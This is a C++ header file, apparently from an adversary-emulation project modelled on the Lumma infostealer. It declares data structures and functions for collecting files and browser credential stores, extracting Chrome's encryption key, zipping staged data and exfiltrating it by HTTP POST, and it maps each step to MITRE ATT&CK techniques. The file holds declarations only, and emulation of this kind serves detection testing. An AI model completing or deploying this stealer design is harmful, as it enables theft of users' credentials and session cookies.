/*
 * This file defines primary infostealer functionality - iterating through directories to steal
 * files of interest and sensitive browser files, compressing stolen files, and exfiltrating
 * the archives.
 */

#pragma once

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif

#include "functions.hpp"
#include "logger.hpp"
#include "util.hpp"
#include "comms.hpp"
#include "config.hpp"

#define MAIN_HEAP_SIZE 12*1024*1024
#define FAIL_OPEN_ZIP 0x54100
#define FAIL_MAX_SEARCH_TERMS_REACHED 0x54101
#define ERROR_MALFORMED_LOCAL_STATE 0x54102

#define NUM_FIREFOX_TERMS 6
#define NUM_CHROME_TERMS 4

#define CHROME_OS_CRYPT_KEY_FIELD "\"os_crypt\""
#define CHROME_ENCRYPTED_KEY_FIELD "\"encrypted_key\""

struct steal_task_context {
    wchar_t curr_search_dir[MAX_PATH*2 + 1];
    wchar_t copy_src_path[MAX_PATH*2 + 1];
    wchar_t copy_dst_path[MAX_PATH*2 + 1];
    char narrow_buf[1024];
    char narrow_buf2[1024];
    char encoded_key_buf[512];
    unsigned char decoded_key_buf[400];
    wchar_t filename_buf[MAX_PATH + 1];
};


struct stealer_context {
    func_pointers fp;
    logger_ctx log_ctx;
    comms_context comms_ctx;
    stealer_config* p_cfg;
    HANDLE h_main_heap;
    steal_task_context* p_task_ctx;
    wchar_t nt_curr_dir[MAX_PATH + 5];
    void* copy_buf;
    size_t copy_buf_size;
};

DWORD SetTaskContext(stealer_context* p_ctx, exfil_config* p_exfil_cfg);

/*
 * CollectFiles:
 *      About:
 *          Creates the staging directory using the path specified by the exfiltration config, then iterates 
 *          through the current task search directory and copies files of interest
 *          to the staging directory.
 *          Target file criteria depends on the search terms and search configurations.
 *          Will recurse up to the recursion level specified by the task context.
 *      Result:
 *          ERROR_SUCCESS on successful staging directory creation, otherwise error code.
 *          Note that even if 0 files are successfully collected after staging directory
 *          creation, the function will still return ERROR_SUCCESS.
 *      MITRE ATT&CK Techniques:
 *          T1083: File and Directory Discovery
 *          T1119: Automated Collection
 *          T1005: Data from Local System
 *          T1074.001: Data Staged: Local Data Staging
 *          T1552.001: Unsecured Credentials: Credentials In Files
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD CollectFiles(stealer_context* p_ctx, exfil_config* p_exfil_cfg, PDWORD num_collected, bool create_staging_dir);

/*
 * CompressToArchive:
 *      About:
 *          Creates a zip archive, specified by dst_zip, of the staging directory specified by src_dir.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise an error code.
 *      MITRE ATT&CK Techniques:
 *          T1560.002: Archive Collected Data: Archive via Library
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD CompressToArchive(stealer_context* p_ctx, const wchar_t* src_dir, const wchar_t* dst_zip);

/*
 * ParseChromeKey:
 *      About:
 *          (Protections scenario variant only). 
 *          Extracts the Chrome key from the local state file JSON blob.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      MITRE ATT&CK Techniques:
 *          T1555.003: Credentials from Password Stores: Credentials from Web Browsers
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD ParseChromeKey(const char* json_blob, char* buf);

/*
 * PerformCollection:
 *      About:
 *          Iterates through each collection task and does the following:
 *              - Creates the required staging directory
 *              - Collects browser or standard files of interest depending on search type
 *      MITRE ATT&CK Techniques:
 *          T1083: File and Directory Discovery
 *          T1119: Automated Collection
 *          T1005: Data from Local System
 *          T1074.001: Data Staged: Local Data Staging
 *          T1552.001: Unsecured Credentials: Credentials In Files
 *          T1555.003: Credentials from Password Stores: Credentials from Web Browsers
 *          T1539: Steal Web Session Cookie
 *          T1217: Browser Information Discovery
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
void PerformCollection(stealer_context* p_ctx);

/*
 * CompressAndExfiltrate:
 *      About:
 *          For each task with collected files, compresses the staging directory and exfiltrates the resulting zip archive.
 *          via HTTP POST requests.
 *      MITRE ATT&CK Techniques:
 *          T1560.002: Archive Collected Data: Archive via Library
 *          T1041: Exfiltration Over C2 Channel
 *          T1020: Automated Exfiltration
 *          T1030: Data Transfer Size Limits
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
void CompressAndExfiltrate(stealer_context* p_ctx);